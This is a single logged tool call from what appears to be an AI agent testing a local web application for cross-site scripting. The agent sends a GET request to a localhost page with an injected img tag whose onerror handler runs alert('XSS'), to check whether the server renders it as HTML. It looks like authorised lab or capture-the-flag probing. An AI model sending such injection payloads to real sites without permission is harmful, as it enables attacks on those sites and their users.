# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证\u003cimg\u003e标签payload是否被服务端保留并渲染为HTML元素而非纯文本","directly_call_identifier":"probe_img_tag_injection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"onerror","method":"GET","query-params":"name=\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"probe_input_value_context","op":"done"}]}
```

